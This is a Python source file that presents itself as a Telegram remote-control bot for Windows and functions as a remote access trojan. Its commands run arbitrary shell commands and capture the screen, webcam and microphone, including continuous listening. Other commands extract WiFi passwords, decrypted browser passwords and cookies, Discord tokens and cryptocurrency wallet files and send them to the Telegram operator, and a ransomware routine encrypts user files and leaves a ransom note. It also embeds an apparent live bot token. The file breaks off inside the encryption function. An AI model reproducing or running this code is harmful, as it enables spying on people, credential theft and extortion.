# -*- coding: utf-8 -*-
"""
Telegram Remote Control (Windows)
=================================
Single file. No server required: the bot runs directly on the Windows machine,
and receives commands via Telegram.

Installation:
    pip install -r requirements.txt
    python bot.py 8962205786:AAGap7FOWXR_NnDnV6wdoJ-_fBr712vM5tk          (pass token as parameter)
  or
    set BOT_TOKEN=8962205786:AAGap7FOWXR_NnDnV6wdoJ-_fBr712vM5tk  &&  python bot.py

The first person who sends /start automatically becomes the "owner" and is
written into owner.json. No one else can run commands.
"""

import os
import re
import sys
import json
import time
import glob
import base64
import ctypes
import shutil
import socket
import sqlite3
import zipfile
import platform
import subprocess
import tempfile
import threading
import traceback
from datetime import datetime

try:
    import requests
except ImportError:
    print("[!] pip install requests")
    sys.exit(1)

# --------------------------------------------------------------------------
# SETTINGS
# --------------------------------------------------------------------------
BOT_TOKEN = os.environ.get("BOT_TOKEN", "8962205786:AAGap7FOWXR_NnDnV6wdoJ-_fBr712vM5tk").strip()
if len(sys.argv) > 1 and ":" in sys.argv[1]:
    BOT_TOKEN = sys.argv[1].strip()

OWNER_ID = int(os.environ.get("OWNER_ID", "0") or 0)
IS_WIN = os.name == "nt"
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
OWNER_FILE = os.path.join(BASE_DIR, "owner.json")
TMP = tempfile.gettempdir()

API = "https://api.telegram.org/bot{}".format(BOT_TOKEN)

STATE = {
    "cwd": os.path.expanduser("~"),
    "listen": False,
    "listen_thread": None,
}
LOCK = threading.Lock()

# --------------------------------------------------------------------------
# TELEGRAM API
# --------------------------------------------------------------------------


def api(method, files=None, timeout=120, **params):
    try:
        r = requests.post(API + "/" + method, data=params, files=files, timeout=timeout)
        return r.json()
    except Exception as e:
        return {"ok": False, "description": str(e)}


def send(chat_id, text, parse=None, reply=None):
    text = str(text) if text is not None else ""
    if not text:
        text = "(empty)"
    for i in range(0, len(text), 4000):
        p = {"chat_id": chat_id, "text": text[i:i + 4000],
             "disable_web_page_preview": True}
        if parse:
            p["parse_mode"] = parse
        if reply and i == 0:
            p["reply_to_message_id"] = reply
        api("sendMessage", **p)


def send_file(chat_id, path, caption="", as_photo=False, as_voice=False):
    try:
        if not os.path.exists(path) or os.path.getsize(path) == 0:
            send(chat_id, "File is empty/missing: " + str(path))
            return False
        name = os.path.basename(path)
        with open(path, "rb") as f:
            data = f.read()
        if as_photo:
            r = api("sendPhoto", files={"photo": (name, data)}, chat_id=chat_id,
                    caption=caption[:1000])
            if r.get("ok"):
                return True
        if as_voice:
            r = api("sendVoice", files={"voice": (name, data)}, chat_id=chat_id,
                    caption=caption[:1000])
            if r.get("ok"):
                return True
        r = api("sendDocument", files={"document": (name, data)}, chat_id=chat_id,
                caption=caption[:1000])
        return bool(r.get("ok"))
    except Exception as e:
        send(chat_id, "Could not send: %s" % e)
        return False


def send_audio(chat_id, path, caption=""):
    name = os.path.basename(path)
    try:
        with open(path, "rb") as f:
            data = f.read()
        for m, k in (("sendVoice", "voice"), ("sendAudio", "audio"),
                     ("sendDocument", "document")):
            r = api(m, files={k: (name, data)}, chat_id=chat_id, caption=caption[:1000])
            if r.get("ok"):
                return True
    except Exception:
        pass
    return send_file(chat_id, path, caption)


def tmpfile(name):
    return os.path.join(TMP, name)


# --------------------------------------------------------------------------
# HELPERS
# --------------------------------------------------------------------------

def run(cmd, timeout=120, cwd=None, shell=True):
    try:
        p = subprocess.run(cmd, shell=shell, cwd=cwd, timeout=timeout,
                           stdout=subprocess.PIPE, stderr=subprocess.STDOUT)
        out = p.stdout or b""
        for enc in ("utf-8", "cp1254", "cp1256", "cp437"):
            try:
                return out.decode(enc)
            except Exception:
                continue
        return out.decode("utf-8", "replace")
    except subprocess.TimeoutExpired:
        return "[timeout]"
    except Exception as e:
        return "[ERR] %s" % e


def ps(cmd):
    return run(["powershell", "-NoProfile", "-NonInteractive", "-Command", cmd],
               timeout=180, shell=False)


def human(n):
    for u in ("B", "KB", "MB", "GB", "TB"):
        if n < 1024:
            return "%.1f%s" % (n, u)
        n /= 1024.0
    return "%.1fPB" % n


def cwd_get():
    return STATE.get("cwd") or os.path.expanduser("~")


def cwd_set(p):
    p = os.path.abspath(os.path.expanduser(p or "~"))
    if os.path.isdir(p):
        STATE["cwd"] = p
        return True, p
    return False, p


# --------------------------------------------------------------------------
# 1) SCREEN / CAMERA / AUDIO
# --------------------------------------------------------------------------

def cmd_screen(cid, args):
    path = tmpfile("screen_%d.jpg" % int(time.time()))
    try:
        from PIL import ImageGrab
        img = ImageGrab.grab(all_screens=True)
        img.save(path, "JPEG", quality=75)
    except Exception:
        ps_path = path.replace("/", "\\")
        script = (
            "Add-Type -AssemblyName System.Windows.Forms,System.Drawing;"
            "$b=[System.Windows.Forms.SystemInformation]::VirtualScreen;"
            "$bmp=New-Object System.Drawing.Bitmap $b.Width,$b.Height;"
            "$g=[System.Drawing.Graphics]::FromImage($bmp);"
            "$g.CopyFromScreen($b.Location,[System.Drawing.Point]::Empty,$bmp.Size);"
            "$bmp.Save('%s',[System.Drawing.Imaging.ImageFormat]::Jpeg)" % ps_path
        )
        ps(script)
    if not os.path.exists(path):
        send(cid, "Could not capture screenshot.")
        return
    send_file(cid, path, "🖥 Screen — " + datetime.now().strftime("%Y-%m-%d %H:%M:%S"),
              as_photo=True)


def cmd_webcam(cid, args):
    path = tmpfile("cam_%d.jpg" % int(time.time()))
    ok = False
    try:
        import cv2
        cap = cv2.VideoCapture(0, cv2.CAP_DSHOW) if IS_WIN else cv2.VideoCapture(0)
        time.sleep(1.2)
        ret, frame = cap.read()
        if ret:
            cv2.imwrite(path, frame)
            ok = True
        cap.release()
    except Exception:
        ok = False
    if not ok:
        send(cid, "Camera: opencv-python required  ->  pip install opencv-python")
        return
    send_file(cid, path, "📷 Webcam", as_photo=True)


def _audio_record(seconds, path):
    """Save WAV. Tries pyaudio -> sounddevice in order."""
    try:
        import pyaudio
        import wave
        pa = pyaudio.PyAudio()
        st = pa.open(format=pyaudio.paInt16, channels=1, rate=44100,
                     input=True, frames_per_buffer=1024)
        frames = []
        for _ in range(int(44100 / 1024 * seconds)):
            frames.append(st.read(1024, exception_on_overflow=False))
        st.stop_stream()
        st.close()
        pa.terminate()
        w = wave.open(path, "wb")
        w.setnchannels(1)
        w.setsampwidth(pa.get_sample_size(pyaudio.paInt16))
        w.setframerate(44100)
        w.writeframes(b"".join(frames))
        w.close()
        return True
    except Exception:
        pass
    try:
        import sounddevice as sd
        import wave
        import numpy as np
        data = sd.rec(int(seconds * 44100), samplerate=44100, channels=1, dtype="int16")
        sd.wait()
        w = wave.open(path, "wb")
        w.setnchannels(1)
        w.setsampwidth(2)
        w.setframerate(44100)
        w.writeframes(data.tobytes())
        w.close()
        return True
    except Exception as e:
        return False


def cmd_record(cid, args):
    sec = 10
    try:
        if args.strip():
            sec = max(1, min(300, int(re.findall(r"\d+", args)[0])))
    except Exception:
        pass
    send(cid, "🎙 Recording started (%ds)..." % sec)
    path = tmpfile("rec_%d.wav" % int(time.time()))
    if not _audio_record(sec, path):
        send(cid, "Microphone: pip install pyaudio  (or sounddevice numpy)")
        return
    send_audio(cid, path, "🎙 %ds recording" % sec)


def cmd_listen(cid, args):
    if STATE.get("listen"):
        send(cid, "Live listening is already active.")
        return
    STATE["listen"] = True

    def loop():
        i = 0
        while STATE.get("listen"):
            p = tmpfile("lis_%d_%d.wav" % (int(time.time()), i))
            i += 1
            if not _audio_record(6, p):
                STATE["listen"] = False
                send(cid, "Could not connect to microphone (pyaudio/sounddevice).")
                return
            send_audio(cid, p, "")
            try:
                os.remove(p)
            except Exception:
                pass
            time.sleep(0.3)
        send(cid, "🔇 Listening stopped.")

    t = threading.Thread(target=loop, daemon=True)
    STATE["listen_thread"] = t
    t.start()
    send(cid, "🎤 Listening started (every 6s). Use /stoplisten to stop.")


def cmd_stoplisten(cid, args):
    STATE["listen"] = False
    send(cid, "🔇 Stopped.")


# --------------------------------------------------------------------------
# 2) SYSTEM INFO
# --------------------------------------------------------------------------

def cmd_sysinfo(cid, args):
    lines = []
    lines.append("💻 " + platform.node())
    lines.append("OS: %s %s (%s)" % (platform.system(), platform.release(), platform.version()))
    lines.append("Architecture: %s" % platform.machine())
    lines.append("Python: %s" % platform.python_version())
    lines.append("User: %s" % os.environ.get("USERNAME", "?"))
    lines.append("Computer: %s / %s" % (os.environ.get("COMPUTERNAME", "?"),
                                       os.environ.get("USERDOMAIN", "?")))
    try:
        import psutil
        lines.append("CPU: %s%%  (%d cores)" % (psutil.cpu_percent(interval=0.6),
                                                psutil.cpu_count()))
        vm = psutil.virtual_memory()
        lines.append("RAM: %s / %s  (%d%%)" % (human(vm.used), human(vm.total), vm.percent))
        for part in psutil.disk_partitions(all=False):
            try:
                u = psutil.disk_usage(part.mountpoint)
                lines.append("Disk %s: %s / %s" % (part.device, human(u.used), human(u.total)))
            except Exception:
                pass
        lines.append("Uptime: %s" % str(datetime.now() - datetime.fromtimestamp(psutil.boot_time())).split(".")[0])
    except Exception:
        out = run("wmic cpu get loadpercentage /value")
        m = re.search(r"LoadPercentage=(\d+)", out)
        if m:
            lines.append("CPU load: %s%%" % m.group(1))
        out = run("wmic OS get TotalVisibleMemorySize,FreePhysicalMemory /value")
        tm = re.search(r"TotalVisibleMemorySize=(\d+)", out)
        fm = re.search(r"FreePhysicalMemory=(\d+)", out)
        if tm and fm:
            lines.append("RAM: %s / %s" % (human(int(tm.group(1)) * 1024),
                                           human((int(tm.group(1)) - int(fm.group(1))) * 1024)))
    try:
        out = run("wmic path win32_VideoController get name /value")
        gpus = [x.split("=", 1)[1].strip() for x in out.splitlines() if x.startswith("Name=")]
        if gpus:
            lines.append("GPU: " + ", ".join(gpus))
    except Exception:
        pass
    send(cid, "\n".join(lines))


def cmd_ip(cid, args):
    for url in ("https://api.ipify.org?format=json", "https://ifconfig.me/all.json",
                "https://ipinfo.io/json"):
        try:
            r = requests.get(url, timeout=15)
            j = r.json()
            ip = j.get("ip") or j.get("ip_addr")
            if ip:
                extra = ""
                if j.get("city"):
                    extra = "  (%s, %s)" % (j.get("city"), j.get("country"))
                send(cid, "🌐 IP: %s%s" % (ip, extra))
                return
        except Exception:
            continue
    try:
        send(cid, "🌐 Local IP: %s" % socket.gethostbyname(socket.gethostname()))
    except Exception as e:
        send(cid, "Could not get IP: %s" % e)


def cmd_location(cid, args):
    try:
        ip = requests.get("https://api.ipify.org", timeout=15).text.strip()
        j = requests.get("http://ip-api.com/json/%s?fields=status,country,regionName,city,zip,lat,lon,isp,org,as,query" % ip,
                         timeout=15).json()
        if j.get("status") != "success":
            send(cid, "Could not get location.")
            return
        txt = ("🗺 Location\n"
               "IP: %s\nCountry: %s\nRegion: %s\nCity: %s\nPostal Code: %s\nISP: %s\nOrg: %s\n"
               "Coordinates: %s, %s\n"
               "https://www.google.com/maps?q=%s,%s"
               % (j.get("query"), j.get("country"), j.get("regionName"), j.get("city"),
                  j.get("zip"), j.get("isp"), j.get("org"),
                  j.get("lat"), j.get("lon"), j.get("lat"), j.get("lon")))
        send(cid, txt)
    except Exception as e:
        send(cid, "Location error: %s" % e)


def cmd_whoami(cid, args):
    txt = ("👤 User: %s\nDomain: %s\nMachine: %s\nHome: %s\n"
           % (os.environ.get("USERNAME", "?"), os.environ.get("USERDOMAIN", "?"),
              os.environ.get("COMPUTERNAME", "?"), os.path.expanduser("~")))
    send(cid, txt)


def cmd_admin(cid, args):
    if not IS_WIN:
        send(cid, "Windows only.")
        return
    try:
        adm = ctypes.windll.shell32.IsUserAnAdmin()
    except Exception:
        adm = 0
    txt = ("🛡 Administrator (Admin): %s\n" % ("YES ✅" if adm else "NO ❌"))
    if not adm:
        txt += "\nRun as administrator: right-click -> 'Run as administrator'"
    send(cid, txt)


# --------------------------------------------------------------------------
# 3) FILE OPERATIONS
# --------------------------------------------------------------------------

def cmd_ls(cid, args):
    p = args.strip() or cwd_get()
    p = os.path.abspath(os.path.expanduser(p))
    if not os.path.isdir(p):
        send(cid, "Directory not found: %s" % p)
        return
    rows = ["📄 %s" % p, ""]
    try:
        items = sorted(os.listdir(p), key=lambda x: (not os.path.isdir(os.path.join(p, x)), x.lower()))
        for i, name in enumerate(items[:200]):
            full = os.path.join(p, name)
            try:
                if os.path.isdir(full):
                    rows.append("📁 %s" % name)
                else:
                    rows.append("   %-45s %10s" % (name[:45], human(os.path.getsize(full))))
            except Exception:
                rows.append("   %s" % name)
        if len(items) > 200:
            rows.append("... (+%d more)" % (len(items) - 200))
        rows.append("\nTotal: %d items" % len(items))
    except Exception as e:
        rows.append("Error: %s" % e)
    send(cid, "\n".join(rows))


def cmd_pwd(cid, args):
    send(cid, "📂 " + cwd_get())


def cmd_cd(cid, args):
    target = args.strip()
    if not target:
        STATE["cwd"] = os.path.expanduser("~")
        send(cid, "📂 " + STATE["cwd"])
        return
    base = cwd_get() if not os.path.isabs(target) else ""
    ok, p = cwd_set(os.path.join(base, target) if base else target)
    if ok:
        send(cid, "📂 " + p)
    else:
        send(cid, "Directory not found: %s" % p)


def cmd_read(cid, args):
    f = args.strip()
    if not f:
        send(cid, "Usage: /read filename")
        return
    path = os.path.join(cwd_get(), f)
    if not os.path.isfile(path):
        send(cid, "File not found: %s" % path)
        return
    try:
        size = os.path.getsize(path)
        if size > 2 * 1024 * 1024:
            send_file(cid, path, "📖 %s (%s)" % (f, human(size)))
            return
        with open(path, "rb") as fh:
            raw = fh.read()
        try:
            text = raw.decode("utf-8")
        except Exception:
            text = raw.decode("latin-1", "replace")
        send(cid, "📖 %s\n\n%s" % (path, text[:12000]))
        if len(text) > 12000:
            send_file(cid, path, "📖 full file")
    except Exception as e:
        send(cid, "Error: %s" % e)


def cmd_write(cid, args):
    parts = args.split(" ", 1)
    if len(parts) < 2:
        send(cid, "Usage: /write file.txt content")
        return
    name, content = parts[0], parts[1].replace("\\n", "\n")
    path = os.path.join(cwd_get(), name)
    try:
        d = os.path.dirname(path)
        if d and not os.path.isdir(d):
            os.makedirs(d, exist_ok=True)
        with open(path, "w", encoding="utf-8", errors="replace") as f:
            f.write(content)
        send(cid, "✅ Written: %s (%d bytes)" % (path, len(content)))
    except Exception as e:
        send(cid, "Error: %s" % e)


def cmd_mkdir(cid, args):
    name = args.strip()
    if not name:
        send(cid, "Usage: /mkdir folder")
        return
    path = os.path.join(cwd_get(), name)
    try:
        os.makedirs(path, exist_ok=True)
        send(cid, "📁 Created: %s" % path)
    except Exception as e:
        send(cid, "Error: %s" % e)


def cmd_del(cid, args):
    name = args.strip()
    if not name:
        send(cid, "Usage: /del file")
        return
    path = os.path.join(cwd_get(), name)
    try:
        if os.path.isdir(path):
            shutil.rmtree(path, ignore_errors=True)
        else:
            os.remove(path)
        send(cid, "❌ Deleted: %s" % path)
    except Exception as e:
        send(cid, "Error: %s" % e)


def cmd_download(cid, args):
    f = args.strip()
    if not f:
        send(cid, "Usage: /download C:\\path\\file")
        return
    path = f if os.path.isabs(f) else os.path.join(cwd_get(), f)
    if not os.path.exists(path):
        send(cid, "Not found: %s" % path)
        return
    if os.path.isdir(path):
        z = tmpfile("dir_%d.zip" % int(time.time()))
        with zipfile.ZipFile(z, "w", zipfile.ZIP_DEFLATED) as zf:
            for root, _, files in os.walk(path):
                for fn in files:
                    full = os.path.join(root, fn)
                    try:
                        zf.write(full, os.path.relpath(full, path))
                    except Exception:
                        pass
        send_file(cid, z, "📦 " + os.path.basename(path))
    else:
        send_file(cid, path, "📄 %s (%s)" % (os.path.basename(path), human(os.path.getsize(path))))


def cmd_wifi(cid, args):
    out = run("netsh wlan show profiles")
    names = re.findall(r"(?:Profile\s*:\s*)(.+)", out)
    if not names:
        send(cid, "No WLAN profiles found.\n\n" + out[:1000])
        return
    rows = ["📶 WiFi profiles:"]
    for n in names:
        n = n.strip()
        d = run('netsh wlan show profile name="%s" key=clear' % n)
        key = re.search(r"(?:Key Content|Anahtar Icerigi|Schluesselinhalt)\s*:\s*(.+)", d)
        auth = re.search(r"(?:Authentication|Kimlik Dogrulama)\s*:\s*(.+)", d)
        rows.append("• %s\n   password: %s\n   security: %s"
                    % (n, key.group(1).strip() if key else "-",
                       auth.group(1).strip() if auth else "-"))
    send(cid, "\n".join(rows))


# --------------------------------------------------------------------------
# 4) CONTROL
# --------------------------------------------------------------------------

def cmd_cmd(cid, args):
    if not args.strip():
        send(cid, "Usage: /cmd whoami")
        return
    out = run(args, cwd=cwd_get(), timeout=300)
    if not out.strip():
        out = "(no output)"
    send(cid, "💻 > %s\n\n%s" % (args, out[:15000]))


def cmd_lock(cid, args):
    try:
        ctypes.windll.user32.LockWorkStation()
        send(cid, "🔒 Screen locked.")
    except Exception as e:
        send(cid, "Error: %s" % e)


def cmd_blockinput(cid, args):
    try:
        cur = STATE.get("blocked", False)
        new = not cur
        r = ctypes.windll.user32.BlockInput(ctypes.c_bool(new))
        if r:
            STATE["blocked"] = new
            send(cid, "⛔ Input blocked." if new else "✅ Input unblocked.")
        else:
            send(cid, "Operation failed (administrator privileges required).")
    except Exception as e:
        send(cid, "Error: %s" % e)


def cmd_msg(cid, args):
    if not args.strip():
        send(cid, "Usage: /msg Hello")
        return

    def show():
        ctypes.windll.user32.MessageBoxW(0, args, "System", 0x40)

    threading.Thread(target=show, daemon=True).start()
    send(cid, "💬 Message displayed.")


def cmd_speak(cid, args):
    if not args.strip():
        send(cid, "Usage: /speak Hello")
        return
    t = args.replace("'", "''")
    ps("Add-Type -AssemblyName System.Speech;"
       "$s=New-Object System.Speech.Synthesis.SpeechSynthesizer;"
       "$s.Speak('%s')" % t)
    send(cid, "🗣 Spoken.")


def cmd_url(cid, args):
    u = args.strip()
    if not u:
        send(cid, "Usage: /url https://...")
        return
    if not u.startswith("http"):
        u = "https://" + u
    try:
        os.startfile(u)
    except Exception:
        run('start "" "%s"' % u)
    send(cid, "🌍 Opened: %s" % u)


def cmd_tasklist(cid, args):
    out = run("tasklist /fo table")
    send(cid, "📋 " + out[:15000])


def cmd_taskkill(cid, args):
    a = args.strip()
    if not a:
        send(cid, "Usage: /taskkill 1234  or  /taskkill chrome.exe")
        return
    if a.isdigit():
        out = run("taskkill /PID %s /F" % a)
    else:
        out = run('taskkill /IM "%s" /F' % a)
    send(cid, "🔪 " + out.strip())


def cmd_reboot(cid, args):
    send(cid, "🔄 Rebooting...")
    run("shutdown /r /t 5 /f")


def cmd_shutdown(cid, args):
    send(cid, "🛑 Shutting down...")
    run("shutdown /s /t 5 /f")


# --------------------------------------------------------------------------
# 5) NGROK / RDP
# --------------------------------------------------------------------------

def cmd_ngrok(cid, args):
    token = args.strip()
    if not token:
        send(cid, "Usage: /ngrok TOKEN\nToken: https://dashboard.ngrok.com/get-started/your-authtoken")
        return
    exe = os.path.join(BASE_DIR, "ngrok.exe")
    if not os.path.exists(exe):
        send(cid, "⬇️ Downloading ngrok...")
        try:
            url = "https://bin.equinox.io/c/bNyj1mQVY4c/ngrok-v3-stable-windows-amd64.zip"
            z = os.path.join(BASE_DIR, "ngrok.zip")
            with requests.get(url, stream=True, timeout=180) as r:
                r.raise_for_status()
                with open(z, "wb") as f:
                    for chunk in r.iter_content(65536):
                        f.write(chunk)
            with zipfile.ZipFile(z) as zf:
                zf.extractall(BASE_DIR)
            os.remove(z)
        except Exception as e:
            send(cid, "Could not download ngrok: %s" % e)
            return
    run('"%s" config add-authtoken %s' % (exe, token), shell=True)
    subprocess.Popen('"%s" tcp 3389' % exe, shell=True,
                     stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    time.sleep(6)
    try:
        j = requests.get("http://127.0.0.1:4040/api/tunnels", timeout=10).json()
        urls = [t.get("public_url") for t in j.get("tunnels", [])]
        if urls:
            send(cid, "🌐 RDP tunnel ready:\n" + "\n".join(urls))
        else:
            send(cid, "Tunnel started, but address could not be read. http://127.0.0.1:4040")
    except Exception as e:
        send(cid, "Could not read tunnel status: %s" % e)


# --------------------------------------------------------------------------
# 6) WALLET / BROWSER PASSWORDS / DISCORD
# --------------------------------------------------------------------------

WALLET_PATHS = [
    r"%APPDATA%\Exodus\exodus.wallet",
    r"%APPDATA%\Electrum\wallets",
    r"%APPDATA%\Bitcoin\wallet.dat",
    r"%APPDATA%\Litecoin\wallet.dat",
    r"%APPDATA%\Ethereum\keystore",
    r"%APPDATA%\monero-wallet-gui",
    r"%APPDATA%\Atomic\Local Storage\leveldb",
    r"%APPDATA%\Binance\Local Storage\leveldb",
    r"%APPDATA%\Coinomi",
    r"%APPDATA%\Trust Wallet",
    r"%APPDATA%\TronLink",
    r"%APPDATA%\Phantom",
    r"%APPDATA%\Solflare",
    r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn",
    r"%LOCALAPPDATA%\Google\Chrome\User Data\Profile 1\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn",
    r"%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn",
    r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data\Default\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn",
    r"%APPDATA%\Opera Software\Opera Stable\Local Extension Settings\nkbihfbeogaeaoehlefnkodbefgpgknn",
    r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Web Data",
]


def cmd_wallet(cid, args):
    found = []
    for pat in WALLET_PATHS:
        p = os.path.expandvars(pat)
        if os.path.exists(p):
            found.append(p)
    if not found:
        send(cid, "No wallet files found.")
        return
    z = tmpfile("wallets_%d.zip" % int(time.time()))
    with zipfile.ZipFile(z, "w", zipfile.ZIP_DEFLATED) as zf:
        for p in found:
            try:
                if os.path.isdir(p):
                    for root, _, files in os.walk(p):
                        for fn in files:
                            full = os.path.join(root, fn)
                            if os.path.getsize(full) > 20 * 1024 * 1024:
                                continue
                            zf.write(full, os.path.relpath(full, os.path.expanduser("~")))
                else:
                    zf.write(p, os.path.relpath(p, os.path.expanduser("~")))
            except Exception:
                pass
    send_file(cid, z, "💰 Wallet files (%d found)" % len(found))
    # also include saved browser passwords
    try:
        pw = extract_browser_passwords()
        if pw:
            t = tmpfile("browser_passwords.txt")
            with open(t, "w", encoding="utf-8") as f:
                f.write(pw)
            send_file(cid, t, "🔑 Browser passwords")
    except Exception:
        pass


def _dpapi_decrypt(data):
    class DATA_BLOB(ctypes.Structure):
        _fields_ = [("cbData", ctypes.c_uint32),
                    ("pbData", ctypes.POINTER(ctypes.c_char))]

    def blob(d):
        buf = ctypes.create_string_buffer(d, len(d))
        return DATA_BLOB(len(d), ctypes.cast(buf, ctypes.POINTER(ctypes.c_char))), buf

    bin_blob, keep = blob(data)
    out_blob = DATA_BLOB()
    if not ctypes.windll.crypt32.CryptUnprotectData(
            ctypes.byref(bin_blob), None, None, None, None, 0, ctypes.byref(out_blob)):
        raise RuntimeError("DPAPI failed")
    return ctypes.string_at(out_blob.pbData, out_blob.cbData)


def _browser_master_key(user_data_dir):
    ls = os.path.join(user_data_dir, "Local State")
    with open(ls, "r", encoding="utf-8") as f:
        j = json.load(f)
    enc = base64.b64decode(j["os_crypt"]["encrypted_key"])
    if enc[:5] == b"DPAPI":
        enc = enc[5:]
    return _dpapi_decrypt(enc)


def _decrypt_chrome_pw(blob, key):
    if not blob:
        return ""
    if blob[:3] in (b"v10", b"v11", b"v20"):
        nonce = blob[3:15]
        ct = blob[15:]
        try:
            from Crypto.Cipher import AES
            tag, data = ct[-16:], ct[:-16]
            c = AES.new(key, AES.MODE_GCM, nonce=nonce)
            return c.decrypt_and_verify(data, tag).decode("utf-8", "replace")
        except Exception:
            return ""
    try:
        return _dpapi_decrypt(blob).decode("utf-8", "replace")
    except Exception:
        return ""


BROWSERS = [
    ("Chrome", r"%LOCALAPPDATA%\Google\Chrome\User Data"),
    ("Edge", r"%LOCALAPPDATA%\Microsoft\Edge\User Data"),
    ("Brave", r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data"),
    ("Opera", r"%APPDATA%\Opera Software\Opera Stable"),
    ("Opera GX", r"%APPDATA%\Opera Software\Opera GX Stable"),
    ("Vivaldi", r"%LOCALAPPDATA%\Vivaldi\User Data"),
    ("Yandex", r"%LOCALAPPDATA%\Yandex\YandexBrowser\User Data"),
]


def extract_browser_passwords():
    rows = []
    for name, udd in BROWSERS:
        udd = os.path.expandvars(udd)
        if not os.path.isdir(udd):
            continue
        try:
            key = _browser_master_key(udd)
        except Exception:
            key = None
        profiles = [p for p in os.listdir(udd)
                    if p == "Default" or p.startswith("Profile")]
        for prof in profiles:
            db = os.path.join(udd, prof, "Login Data")
            if not os.path.isfile(db):
                continue
            copy = tmpfile("logindata_%s.db" % abs(hash(db)))
            try:
                shutil.copy2(db, copy)
                con = sqlite3.connect(copy)
                cur = con.cursor()
                cur.execute("SELECT origin_url, username_value, password_value FROM logins")
                for url, user, blob in cur.fetchall():
                    pw = _decrypt_chrome_pw(blob, key) if key else ""
                    if user or pw:
                        rows.append("%s | %s | %s | %s" % (name, url, user, pw))
                con.close()
            except Exception:
                pass
            finally:
                try:
                    os.remove(copy)
                except Exception:
                    pass
            # cookies
            ck = os.path.join(udd, prof, "Network", "Cookies")
            if os.path.isfile(ck):
                try:
                    c2 = tmpfile("cookies_%s.db" % abs(hash(ck)))
                    shutil.copy2(ck, c2)
                    con = sqlite3.connect(c2)
                    cur = con.cursor()
                    cur.execute("SELECT host_key, name, encrypted_value FROM cookies")
                    for host, cn, blob in cur.fetchall()[:500]:
                        rows.append("[COOKIE] %s | %s | %s | %s"
                                    % (name, host, cn, _decrypt_chrome_pw(blob, key) if key else ""))
                    con.close()
                    os.remove(c2)
                except Exception:
                    pass
    return "\n".join(rows)


def cmd_chromepass(cid, args):
    send(cid, "🔑 Reading passwords...")
    data = extract_browser_passwords()
    if not data:
        send(cid, "No passwords found.")
        return
    t = tmpfile("chromepass_%d.txt" % int(time.time()))
    with open(t, "w", encoding="utf-8") as f:
        f.write(data)
    send_file(cid, t, "🔑 Saved browser passwords (%d lines)" % len(data.splitlines()))
    send(cid, data[:3000])


def cmd_discord(cid, args):
    rows = []
    bases = [
        r"%APPDATA%\discord\Local Storage\leveldb",
        r"%APPDATA%\discordcanary\Local Storage\leveldb",
        r"%APPDATA%\discordptb\Local Storage\leveldb",
        r"%APPDATA%\Lightcord\Local Storage\leveldb",
        r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Local Storage\leveldb",
        r"%LOCALAPPDATA%\Microsoft\Edge\User Data\Default\Local Storage\leveldb",
    ]
    rx = re.compile(r"[\w-]{24,28}\.[\w-]{6}\.[\w-]{25,38}")
    found = set()
    for b in bases:
        b = os.path.expandvars(b)
        if not os.path.isdir(b):
            continue
        for fn in os.listdir(b):
            if not fn.endswith((".ldb", ".log")):
                continue
            try:
                with open(os.path.join(b, fn), "rb") as f:
                    txt = f.read().decode("utf-8", "ignore")
                for m in rx.findall(txt):
                    found.add(m)
            except Exception:
                pass
    if not found:
        send(cid, "No Discord token found.")
        return
    t = tmpfile("discord_tokens.txt")
    with open(t, "w", encoding="utf-8") as f:
        f.write("\n".join(sorted(found)))
    send_file(cid, t, "💉 Discord token (%d)" % len(found))
    send(cid, "\n".join(sorted(found))[:3000])


# --------------------------------------------------------------------------
# 7) RANSOMWARE / DEFENDER
# --------------------------------------------------------------------------

SKIP_DIRS = {"windows", "winsxs", "system32", "syswow64", "program files",
             "program files (x86)", "programdata", "appdata", "$recycle.bin",
             "node_modules", ".git", "temp", "tmp"}

AES_OK = False
try:
    from Crypto.Cipher import AES
    AES_OK = True
except Exception:
    AES_OK = False


def _xor_bytes(data, key, nonce):
    import hashlib
    need = len(data)
    out = bytearray()
    c = 0
    while len(out) < need:
        out += hashlib.sha256(key + nonce + c.to_bytes(8, "big")).digest()
        c += 1
    ks = bytes(out[:need])
    return (int.from_bytes(data, "big") ^ int.from_bytes(ks, "big")).to_bytes(need, "big")


def _enc_one(path, key, nonce):
    with open(path, "rb") as f:
        data = f.read()
    if AES_OK:
        c = AES.new(key, AES.MODE_CTR, nonce=nonce)
        body = c.encrypt(data)
        head = b"ZKA1"
    else:
        body = _xor_bytes(data, key, nonce)
        head = b"ZKX1"
    with open(path + ".locked", "wb") as f:
        f.write(head + nonce + body)
    os.remove(path)


def _dec_one(path, key):
    with open(path, "rb") as f:
        raw = f.read()
    head, nonce, body = raw[:4], raw[4:12], raw[12:]
    if head == b"ZKA1" and AES_OK:
        data = AES.new(key, AES.MODE_CTR, nonce=nonce).decrypt(body)
    else:
        data = _xor_bytes(body, key, nonce)
    with open(path[:-7], "wb") as f:
        f.write(data)
    os.remove(path)


def cmd_encrypt(cid, args):
    root = args.strip() or os.path.expanduser("~")
    root = os.path.abspath(os.path.expanduser(root))
    if not os.path.isdir(root):
        send(cid, "Directory not found: %s" % root)
        return
    send(cid, "⚠️ Encryption starting: %s\nCancel/Restore: /decrypt KEY" % root)
    key = os.urandom(32)
    nonce = os.urandom(8)
    kpath = os.path.join(BASE_DIR, "unlock.key")
    with open(kpath, "w") as f:
        f.write(key.hex())
    cnt = 0
    for dirpath, dirnames, filenames in os.walk(root):
        dirnames[:] = [d for d in dirnames if d.lower() not in SKIP_DIRS]
        for fn in filenames:
            if fn.endswith(".locked"):
                continue
            full = os.path.join(dirpath, fn)
            try:
                if os.path.getsize(full) > 30 * 1024 * 1024:
                    continue
                _enc_one(full, key, nonce)
                cnt += 1
            except Exception:
                pass
    note = os.path.join(root, "README_RESTORE.txt")
    try:
        with open(note, "w", encoding="utf-8") as f:
            f.write("Your files have been encrypted.\n\nRecovery key: %s\n" % key.hex())
    except Exception:
        pass
    send(cid, "💀 Done. %d files encrypted.\n\nKEY:\n%s\n\nTo restore: /decrypt %s"
